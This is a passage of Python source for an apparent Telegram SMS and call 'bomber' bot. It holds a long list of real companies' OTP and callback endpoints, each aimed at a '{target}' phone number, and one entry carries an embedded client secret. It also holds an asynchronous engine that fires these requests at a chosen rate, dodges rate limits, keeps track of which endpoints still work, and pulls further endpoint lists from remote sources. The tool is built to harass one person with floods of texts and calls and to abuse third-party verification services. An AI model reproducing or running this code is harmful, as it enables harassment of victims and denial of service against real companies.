        {"name": 'Delitime', "method": 'POST', "url": 'https://api.delitime.ru/api/v2/signup', "data": {'SignupForm[username]': '{intl}', 'SignupForm[device_type]': '3'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['true']},
        {"name": 'ICQ', "method": 'POST', "url": 'https://www.icq.com/smsreg/requestPhoneValidation.php', "data": {'msisdn': '{intl}', 'locale': 'en', 'k': 'ic1rtwz1s1Hj1O0r', 'r': '45559'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['200']},
        {"name": 'Qlean', "method": 'POST', "url": 'https://qlean.ru/clients-api/v2/sms_codes/auth/request_code', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['request_id']},
        {"name": 'QIWI', "method": 'POST', "url": 'https://mobile-api.qiwi.com/oauth/authorize', "data": {'response_type': 'urn:qiwi:oauth:response-type:confirmation-id', 'username': '{intl}', 'client_id': 'android-qw', 'client_secret': 'zAm4FKq9UnSe7id'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['confirmation_id']},
    ],
    "call": [
        {"name": 'Amazon Support Call', "method": 'POST', "url": 'https://www.amazon.in/gp/help/customer/contact-us/api/callback', "data": {'phoneNumber': '{intl}', 'issue': 'callback'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['callback', 'success']},
        {"name": 'Flipkart Support Call', "method": 'POST', "url": 'https://www.flipkart.com/api/1/support/callback', "data": {'phone': '{target}', 'channel': 'call'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'Zomato Support Call', "method": 'POST', "url": 'https://www.zomato.com/api/v1/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'Meesho Support Call', "method": 'POST', "url": 'https://www.meesho.com/api/v1/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'Swiggy Support Call', "method": 'POST', "url": 'https://www.swiggy.com/api/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'BigBasket Support Call', "method": 'POST', "url": 'https://www.bigbasket.com/api/v1/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'Paytm Support Call', "method": 'POST', "url": 'https://paytm.com/api/v1/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'PhonePe Support Call', "method": 'POST', "url": 'https://www.phonepe.com/api/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'GPay Support Call', "method": 'POST', "url": 'https://support.google.com/pay/api/callback', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'MobiKwik Support Call', "method": 'POST', "url": 'https://www.mobikwik.com/api/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'Navi Support Call', "method": 'POST', "url": 'https://navi.com/api/v1/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'Razorpay Support Call', "method": 'POST', "url": 'https://api.razorpay.com/v1/support/callback', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'BharatPe Support Call', "method": 'POST', "url": 'https://api.bharatpe.in/v1/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'Ola Support Call', "method": 'POST', "url": 'https://api.olacabs.com/v1/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'Uber Support Call', "method": 'POST', "url": 'https://www.uber.com/api/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'IRCTC Support Call', "method": 'POST', "url": 'https://www.irctc.co.in/eticketing/api/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'MakeMyTrip Support Call', "method": 'POST', "url": 'https://www.makemytrip.com/api/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'OYO Support Call', "method": 'POST', "url": 'https://www.oyorooms.com/api/support/callback', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'Instagram Support Call', "method": 'POST', "url": 'https://www.instagram.com/api/v1/support/callback', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'Telegram Support Call', "method": 'POST', "url": 'https://my.telegram.org/auth/support_callback', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['success']},
        {"name": 'Amazon Call Me', "method": 'POST', "url": 'https://www.amazon.in/ap/otp/callme', "data": {'phoneNumber': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Flipkart Call Me', "method": 'POST', "url": 'https://www.flipkart.com/api/5/user/otp/call', "data": {'phoneNumber': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Zomato Call Me', "method": 'POST', "url": 'https://www.zomato.com/php/call_me.php', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Meesho Call Me', "method": 'POST', "url": 'https://www.meesho.com/api/v1/auth/call-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Paytm Call Me', "method": 'POST', "url": 'https://accounts.paytm.com/api/v1/otp/call', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'PhonePe Call Me', "method": 'POST', "url": 'https://www.phonepe.com/api/auth/call-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Google Call Me', "method": 'POST', "url": 'https://accounts.google.com/api/v1/otp/callme', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Telegram Call Me', "method": 'POST', "url": 'https://my.telegram.org/auth/call', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'WhatsApp Call Me', "method": 'POST', "url": 'https://www.whatsapp.com/api/v1/otp/call', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Instagram Call Me', "method": 'POST', "url": 'https://www.instagram.com/api/v1/accounts/send_voice_code/', "data": {'phone_number': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Facebook Call Me', "method": 'POST', "url": 'https://www.facebook.com/api/v1/sms/call', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Snapchat Call Me', "method": 'POST', "url": 'https://web.snapchat.com/api/v1/otp/call', "data": {'phoneNumber': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Twitter Call Me', "method": 'POST', "url": 'https://api.twitter.com/1.1/account/begin_phone_verification.json', "data": {'phone_number': '{intl}', 'voice': '1'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'BigBasket Call Me', "method": 'POST', "url": 'https://www.bigbasket.com/auth/call-otp/', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'MobiKwik Call Me', "method": 'POST', "url": 'https://www.mobikwik.com/api/v1/auth/call-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Navi Call Me', "method": 'POST', "url": 'https://navi.com/api/v1/auth/call-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Razorpay Call Me', "method": 'POST', "url": 'https://api.razorpay.com/v1/otp/call', "data": {'phone': '{intl}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'BharatPe Call Me', "method": 'POST', "url": 'https://api.bharatpe.in/v1/auth/call-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'GPay Merchant Call', "method": 'POST', "url": 'https://business.google.com/payments/api/call', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Paytm Merchant Call', "method": 'POST', "url": 'https://business.paytm.com/api/v1/auth/call', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'PW Call Me', "method": 'POST', "url": 'https://api.pw.live/v1/auth/call-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Swiggy Call Me', "method": 'POST', "url": 'https://www.swiggy.com/mapi/auth/call-otp', "data": {'mobile': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Blinkit Call Me', "method": 'POST', "url": 'https://blinkit.com/api/v1/auth/call-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Zepto Call Me', "method": 'POST', "url": 'https://zeptoapi.com/api/v1/auth/call-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Myntra Call Me', "method": 'POST', "url": 'https://www.myntra.com/gateway/v2/auth/otp/call', "data": {'mobileNumber': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Ajio Call Me', "method": 'POST', "url": 'https://login.web.ajio.com/api/auth/callOTP', "data": {'mobileNumber': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'OYO Call Me', "method": 'POST', "url": 'https://www.oyorooms.com/api/otp/call', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'RedBus Call Me', "method": 'POST', "url": 'https://m.redbus.in/api/callOtp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'IRCTC Call Me', "method": 'POST', "url": 'https://www.irctc.co.in/eticketing/api/otp/call', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'CRED Call Me', "method": 'POST', "url": 'https://api.cred.club/api/v1/auth/call-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Groww Call Me', "method": 'POST', "url": 'https://api.groww.in/v1/auth/call-otp', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Dream11 Call Me', "method": 'POST', "url": 'https://api.dream11.com/callsms', "data": {'mobileNum': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Unacademy Call Me', "method": 'POST', "url": 'https://unacademy.com/api/v1/user/call_otp/', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'ShareChat Call Me', "method": 'POST', "url": 'https://api.sharechat.com/v1/otp/call', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Truecaller Call Me', "method": 'POST', "url": 'https://api.truecaller.com/v1/otp/call', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Jio Call Me', "method": 'POST', "url": 'https://www.jio.com/api/otp/call', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Airtel Call Me', "method": 'POST', "url": 'https://www.airtel.in/api/otp/call', "data": {'phone': '{target}'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json'}, "ind": ['call', 'otp']},
        {"name": 'Makaan Call', "method": 'GET', "url": 'https://www.makaan.com/apis/nc/sendOtpOnCall/16257065/{target}', "ind": ['2XX']},
        {"name": 'RealEstateIndia Call', "method": 'POST', "url": 'https://www.realestateindia.com/mobile-script/indian_mobile_verification_form.php', "data": {'action_id': 'call_to_otp', 'mob_num': '{target}', 'member_id': '1547045'}, "headers": {'Content-Type': 'application/x-www-form-urlencoded', 'X-Requested-With': 'XMLHttpRequest', 'Referer': 'https://www.realestateindia.com/thanks.php?newreg'}, "ind": ['Y']},
        {"name": 'MagicBricks Call', "method": 'GET', "url": 'https://api.magicbricks.com/bricks/verifyOnCall.html', "ind": ['callmade']},
        {"name": 'Career360 Call', "method": 'POST', "url": 'https://www.careers360.com/ajax/no-cache/user/otp-send', "data": {'mobile_number': '{target}', 'method': 'call', 'uid': '12692588'}, "headers": {'Content-Type': 'application/json', 'Accept': 'application/json', 'X-Requested-With': 'XMLHttpRequest'}, "ind": ['success']},
    ],

}


SERVICES = {"sms": [], "call": []}
_SEEN = {"sms": set(), "call": set()}


def add_service(ep):
    if not ep:
        return False
    k = ep["kind"]
    if ep["key"] in _SEEN[k]:
        return False
    if len(SERVICES[k]) >= MAX_ENDPOINTS_PER_KIND:
        return False
    _SEEN[k].add(ep["key"])
    SERVICES[k].append(ep)
    return True


def load_services(reload=False):
    global SERVICES, _SEEN
    SERVICES = {"sms": [], "call": []}
    _SEEN = {"sms": set(), "call": set()}

    for path in (SERVICES_FILE, REMOTE_FILE):
        if path.exists():
            raw = read_json(path)
            if raw is not None:
                for ep in flatten(raw):
                    add_service(ep)

    # builtin famous-app endpoints (hamesha available)
    for _k in ("sms", "call"):
        for _raw in BUILTIN_RAW.get(_k, ()):
            _ep = _norm(_raw, _k)
            if _ep:
                add_service(_ep)

    # alive first
    for k in ("sms", "call"):
        SERVICES[k].sort(key=lambda e: (0 if e["key"] in ALIVE else 1))

    print(f"[load] services: sms={len(SERVICES['sms'])} call={len(SERVICES['call'])}")
    return SERVICES


def load_alive():
    if ALIVE_FILE.exists():
        raw = read_json(ALIVE_FILE) or {}
        keys = raw.get("keys") if isinstance(raw, dict) else raw
        if isinstance(keys, list):
            ALIVE.update(str(k) for k in keys)


def save_alive():
    try:
        ALIVE_FILE.write_text(json.dumps({"keys": sorted(ALIVE), "ts": int(time.time())}),
                              encoding="utf-8")
    except Exception as ex:
        print("[alive save]", ex)


def load_sources():
    src = list(DEFAULT_SOURCES)
    if SOURCES_FILE.exists():
        for line in SOURCES_FILE.read_text(encoding="utf-8", errors="ignore").splitlines():
            line = line.strip()
            if line.startswith("http"):
                src.append(line)
    return src


async def fetch_remote(session=None):
    """pull public endpoint lists → remote_services.json"""
    urls = load_sources()
    own = session is None
    if own:
        session = aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=8))
    got = []
    try:
        for url in urls:
            try:
                async with session.get(url, timeout=aiohttp.ClientTimeout(total=15)) as r:
                    if r.status != 200:
                        continue
                    raw = await r.json(content_type=None)
                for ep in flatten(raw):
                    got.append(ep)
            except Exception as ex:
                print(f"[remote] {url.split('/')[-1]}: {ex}")
    finally:
        if own:
            await session.close()
    if got:
        # dedupe & write raw-ish normalized form
        seen = set()
        out = []
        for ep in got:
            if ep["key"] in seen:
                continue
            seen.add(ep["key"])
            out.append({
                "url": ep["url"], "method": ep["method"], "data": ep["data"],
                "headers": ep["headers"], "json": ep["json"],
                "kind": ep["kind"], "ind": ep["ind"], "name": ep["name"],
            })
        try:
            REMOTE_FILE.write_text(json.dumps(out)[:], encoding="utf-8")
        except Exception as ex:
            print("[remote save]", ex)
        print(f"[remote] fetched {len(out)} endpoints")
    return len(got)


# ──────────────────────────────  ENGINE  ────────────────────────────

BAD_BODY = ('"success":false', '"success": false', '"status":false', '"status": false',
            '"error":true', '"error": true')

FAIL_WORDS = (
    "invalid", "not valid", "wrong", "error", "failed", "failure", "too many",
    "rate limit", "limit exceeded", "blocked", "banned", "forbidden", "denied",
    "expired", "unsupported", "not found", "no such", "try again", "captcha",
    "already used", "already exists", "enter valid", "not allowed",
    "اشتباه", "نامعتبر", "خطا",
)
SUCCESS_WORDS = (
    "success", "sent", "otp", "verif", "code", "ok", "true",
    '"status":200', '"status": 200', '"status":0', '"status": 0',
)

EP_STATE = {}   # key -> {"fail": int, "until": float, "next": float, "ok": bool}


def _state(key):
    st = EP_STATE.get(key)
    if st is None:
        st = {"fail": 0, "until": 0.0, "next": 0.0, "ok": False}
        EP_STATE[key] = st
    return st


def _on_ok(key):
    st = _state(key)
    st["fail"] = 0
    st["until"] = 0.0
    st["ok"] = True


def _on_fail(key, kind, now):
    st = _state(key)
    st["ok"] = False
    if kind == "http404":
        st["until"] = now + 300
        return
    if kind == "http429":
        st["until"] = now + 90
        return
    st["fail"] = st.get("fail", 0) + 1
    f = st["fail"]
    if kind == "conn":
        if f >= 2:
            st["until"] = now + min(180, 15 * (2 ** min(f - 2, 3)))
    elif f >= 3:
        st["until"] = now + min(120, 20 * f)


def judge(status: int, body: str, inds):
    low = (body or "").lower().strip()
    if status == 0 or status in (403, 404, 405, 429):
        return False, False
    if any(b in low for b in BAD_BODY):
        return False, False
    bad_word = any(w in low for w in FAIL_WORDS)
    alive = status in (200, 201, 202, 400, 422)
    if bad_word:
        return False, alive
    hit = False
    if 200 <= status < 300:
        if any(i and i.lower() in low for i in inds):
            hit = True
        elif (not low) or any(w in low for w in SUCCESS_WORDS):
            hit = True
    return hit, alive


async def fire(session, ep, ph):
    url = rstr(ep["url"], ph)
    headers = {rstr(k, ph): rstr(v, ph) for k, v in (ep.get("headers") or {}).items()}
    headers.setdefault("User-Agent", ph["{ua}"])
    data = robj(ep["data"], ph) if ep.get("data") is not None else None
    timeout = aiohttp.ClientTimeout(total=4.5, connect=2.5, sock_connect=2.5, sock_read=3.5)
    method = ep["method"]
    if method == "GET":
        params = data if isinstance(data, dict) else None
        async with session.get(url, params=params, headers=headers,
                               timeout=timeout, ssl=False) as r:
            text = (await r.text(errors="ignore"))[:4000]
            return r.status, text
    kw = {}
    if ep["json"] and isinstance(data, (dict, list)):
        kw["json"] = data
    elif isinstance(data, dict):
        kw["data"] = {k: (json.dumps(v) if isinstance(v, (dict, list)) else v)
                      for k, v in data.items()}
    elif isinstance(data, str):
        kw["data"] = data
    async with session.request(method, url, headers=headers, timeout=timeout, **kw) as r:
        text = (await r.text(errors="ignore"))[:4000]
        return r.status, text


class Job:
    __slots__ = ("jid", "uid", "chat_id", "phone", "mode", "speed", "limit",
                 "started", "ends", "stop", "sent", "hit", "ok", "bad", "err",
                 "alive", "pool", "msg_id", "ph", "alive_keys", "rps")

    def __init__(self, jid, uid, chat_id, phone, mode, speed, limit):
        self.jid = jid
        self.uid = uid
        self.chat_id = chat_id
        self.phone = phone
        self.mode = mode
        self.speed = speed
        self.limit = limit
        self.started = time.time()
        self.ends = self.started + limit
        self.stop = False
        self.sent = self.hit = self.ok = self.bad = self.err = 0
        self.alive = 0
        self.pool = 0
        self.msg_id = None
        self.ph = phone_ctx(phone)
        self.alive_keys = set()
        self.rps = 0.0


JOBS = {}
USER_JOBS = {}
JID = [0]
GLOBAL_ON = True


def new_jid() -> int:
    JID[0] += 1
    return JID[0]


async def engine(job: Job, pool, session):
    rate = max(1, int(RATE.get(job.speed, 15)))
    n = len(pool)
    if not n:
        return

    # per-endpoint cooldown (global state shared between jobs)
    cd = max(0.25, min(2.0, (n / rate) * 0.85))
    hot = [e for e in pool if e["key"] in ALIVE or EP_STATE.get(e["key"], {}).get("ok")]
    hot_keys = {e["key"] for e in hot}
    hot_cd = max(0.10, min(1.0, (len(hot) / rate) * 0.85)) if hot else 0.5
    cursor = [0]
    hot_cursor = [0]

    def touch(ep, now, step):
        st = _state(ep["key"])
        if st["until"] <= now and st["next"] <= now:
            st["next"] = now + step
            return True
        return False

    def pick(now):
        hl = len(hot)
        if hl:
            hc = max(0.10, min(1.0, (hl / rate) * 0.85))
            for _ in range(min(hl, 48)):
                idx = hot_cursor[0] % hl
                hot_cursor[0] += 1
                ep = hot[idx]
                if touch(ep, now, hc):
                    return ep
        for _ in range(min(n, 64)):
            idx = cursor[0] % n
            cursor[0] += 1
            ep = pool[idx]
            if touch(ep, now, cd):
                return ep
        for i in range(n):
            idx = (cursor[0] + i) % n
            ep = pool[idx]
            if touch(ep, now, cd):
                cursor[0] = idx + 1
                return ep
        return None

    sem = asyncio.Semaphore(max(32, min(900, int(rate * 2.5))))

    async def one(ep):
        async with sem:
            if job.stop:
                return
            try:
                st, body = await fire(session, ep, job.ph)
            except Exception:
                job.sent += 1
                job.err += 1
                _on_fail(ep["key"], "conn", time.monotonic())
                return
            now = time.monotonic()
            key = ep["key"]
            job.sent += 1
            hit, alive = judge(st, body, ep["ind"])
            if st < 400:
                job.ok += 1
            elif st < 500:
                job.bad += 1
            else:
                job.err += 1
            if hit:
                job.hit += 1
                _on_ok(key)
                if key not in job.alive_keys:
                    job.alive_keys.add(key)
                    ALIVE.add(key)
                    job.alive = len(job.alive_keys)
                if key not in hot_keys:
                    hot_keys.add(key)
                    hot.append(ep)
            elif alive:
                _on_ok(key)
                if key not in job.alive_keys:
                    job.alive_keys.add(key)
                    ALIVE.add(key)
                    job.alive = len(job.alive_keys)
            elif st == 429:
                _on_fail(key, "http429", now)
            elif st in (404, 405):
                _on_fail(key, "http404", now)
            elif st >= 500:
                _on_fail(key, "http5xx", now)
            else:
                _on_fail(key, "http4xx", now)

    tasks = set()
    step = 1.0 / rate
    next_slot = time.monotonic()
    max_burst = max(2, int(rate * 0.25))

    def spawn(ep):
        t = asyncio.create_task(one(ep))
        tasks.add(t)
        t.add_done_callback(tasks.discard)

    while not job.stop and time.time() < job.ends and GLOBAL_ON:
        now = time.monotonic()
        if next_slot < now - 0.25:
            next_slot = now - 0.25
        k = 0
        while next_slot <= now and k < max_burst:
            next_slot += step
            k += 1
        while k > 0 and not job.stop and time.time() < job.ends and GLOBAL_ON:
            k -= 1
            ep = pick(now)
            if ep is None:
                break
            spawn(ep)
        await asyncio.sleep(0.01)

    if tasks:
        try:
            await asyncio.wait_for(asyncio.gather(*list(tasks), return_exceptions=True),
                                   timeout=6)
        except Exception:
            pass


def mode_label(mode: str) -> str:
    if mode == "call":
        return "📞 ᴄᴀʟʟ"
    if mode == "mix":
        return "💥 ᴍɪx (sᴍs+ᴄᴀʟʟ)"
    return "💬 sᴍs"


def pool_for(mode: str):
    if mode == "mix":
        s = SERVICES["sms"]
        c = SERVICES["call"]
        if not c:
            return list(s)
        if not s:
            return list(c)
        reps = max(1, min(8, int(round(0.35 / 0.65 * len(s) / max(1, len(c))))))
        pool = list(s)
        for i in range(len(c) * reps):
            pool.append(c[i % len(c)])
        random.shuffle(pool)
        return pool
    return list(SERVICES[mode])


def panel_text(job: Job) -> str:
    now = time.time()
    return R(
        T["live"],
        phone=job.phone,
        mode=mode_label(job.mode),
        speed=job.speed,
        rate=RATE.get(job.speed, 15),
        rps=int(round(job.rps)),
        elapsed=fmt_sec(now - job.started),
        limit=fmt_sec(job.limit),
        left=fmt_sec(job.ends - now),
        sent=job.sent,
        hit=job.hit,
        ok=job.ok,
        bad=job.bad,
        err=job.err,
        alive=job.alive,
        pool=job.pool,
    )


def kb_job(job: Job):
    return kbm([[
        InlineKeyboardButton(text=T["btn_stop"], callback_data=f"stop:{job.jid}")
    ]])


def _kb_nostyle(kb):
    """style field hata ke naya keyboard (purane client / API ke liye fallback)"""
    try:
        if kb is None:
            return None
        rows = []
        for row in kb.inline_keyboard:
            nrow = []
            for b in row:
                kw = {"text": b.text}
                if b.callback_data:
                    kw["callback_data"] = b.callback_data
                if b.url:
                    kw["url"] = b.url
                ic = getattr(b, "icon_custom_emoji_id", None)
                if ic:
                    kw["icon_custom_emoji_id"] = ic
                nrow.append(InlineKeyboardButton(**kw))
            rows.append(nrow)
        return InlineKeyboardMarkup(inline_keyboard=rows)
    except Exception:
        return kb


def _style_rejected(ex) -> bool:
    low = str(ex).lower()
    return ("style" in low) or ("can't parse inline keyboard" in low)


async def edit_msg(chat_id, msg_id, text, kb=None):
    global BTN_STYLE_ON
    if not msg_id or not BOT:
        return
    for attempt in (1, 2):
        try:
            await BOT.edit_message_text(text=text, chat_id=chat_id, message_id=msg_id,
                                        reply_markup=kb, parse_mode="HTML",
                                        disable_web_page_preview=True)
            return
        except Exception as ex:
            if "message is not modified" in str(ex):
                return
            if attempt == 1 and BTN_STYLE_ON and _style_rejected(ex):
                BTN_STYLE_ON = False
                kb = _kb_nostyle(kb)
                continue
            print("[edit]", ex)
            return


async def send_msg(chat_id, text, kb=None):
    global BTN_STYLE_ON
    if not BOT:
        return None
    for attempt in (1, 2):
        try:
            return await BOT.send_message(chat_id, text, reply_markup=kb,
                                          parse_mode="HTML", disable_web_page_preview=True)
        except Exception as ex:
            if attempt == 1 and BTN_STYLE_ON and _style_rejected(ex):
                BTN_STYLE_ON = False
                kb = _kb_nostyle(kb)
                continue
            print("[send]", ex)
            return None
    return None


async def run_job(bot, job: Job):
    pool = pool_for(job.mode)
    if not pool:
        await send_msg(job.chat_id, R(T["no_pool"]))
        finish_job(job)
        return
    job.pool = len(pool)

    m = await send_msg(job.chat_id, panel_text(job), kb_job(job))
    job.msg_id = m.message_id if m else None

    conn = aiohttp.TCPConnector(limit=0, limit_per_host=0, ttl_dns_cache=300,
                                keepalive_timeout=30, enable_cleanup_closed=True)
    session = aiohttp.ClientSession(
        connector=conn,
        timeout=aiohttp.ClientTimeout(total=5, connect=2.5, sock_read=3.5),
    )
    eng = asyncio.create_task(engine(job, pool, session))
    prev_sent, prev_t = 0, time.time()
    try:
        while not eng.done():
            await asyncio.sleep(1.5)
            now = time.time()
            job.rps = (job.sent - prev_sent) / max(0.2, now - prev_t)
            prev_sent, prev_t = job.sent, now
            await edit_msg(job.chat_id, job.msg_id, panel_text(job), kb_job(job))
            if now >= job.ends:
                job.stop = True
        await asyncio.gather(eng, return_exceptions=True)
    except Exception as ex:
        print("[job]", ex)
        job.stop = True
    finally:
        try:
            await session.close()
        except Exception:
            pass

    now = time.time()
    if job.stop and now < job.ends:
        txt = R(T["stopped"], sent=job.sent, hit=job.hit, ok=job.ok, bad=job.bad,
                err=job.err, elapsed=fmt_sec(now - job.started))
    else:
        txt = R(T["timeup"], sent=job.sent, hit=job.hit, ok=job.ok, bad=job.bad,
                err=job.err, elapsed=fmt_sec(now - job.started))
    await edit_msg(job.chat_id, job.msg_id, txt, None)
    finish_job(job)


def finish_job(job: Job):
    try:
        if job.alive_keys:
            save_alive()
    except Exception:
        pass
    JOBS.pop(job.jid, None)
    lst = USER_JOBS.get(job.uid)
    if lst and job.jid in lst:
        lst.remove(job.jid)
        if not lst:
            USER_JOBS.pop(job.uid, None)


# ──────────────────────────────  KEYBOARDS  ─────────────────────────

# ──────────  BUTTON COLOUR + PREMIUM ICON + KB BUILDER  ─────────────

_IKM = InlineKeyboardMarkup

BTN_STYLE_ON = True        # agar Telegram "style" reject kare → auto off ho jata hai

# small-caps letters (ᴏɴ / ᴏꜰꜰ / ᴀᴅᴅ ...) ko normal letters me badalne ke liye
_SC_MAP = {
    "ᴀ": "a", "ʙ": "b", "ᴄ": "c", "ᴅ": "d", "ᴇ": "e", "ꜰ": "f", "ɢ": "g",
    "ʜ": "h", "ɪ": "i", "ᴊ": "j", "ᴋ": "k", "ʟ": "l", "ᴍ": "m", "ɴ": "n",
    "ᴏ": "o", "ᴘ": "p", "ǫ": "q", "ʀ": "r", "ꜱ": "s", "ᴛ": "t", "ᴜ": "u",
    "ᴠ": "v", "ᴡ": "w", "ʏ": "y", "ᴢ": "z", "ғ": "f", "ʟ": "l",
}
_SC_TABLE = str.maketrans(_SC_MAP)

_GREEN_WORDS = {
    "start", "verify", "join", "approve", "allow", "add", "save", "send",
    "confirm", "yes", "ok", "done", "on", "enable", "open", "link", "new",
    "buy", "pay", "go", "run", "apply", "accept", "unban", "resume", "check",
}
_RED_WORDS = {
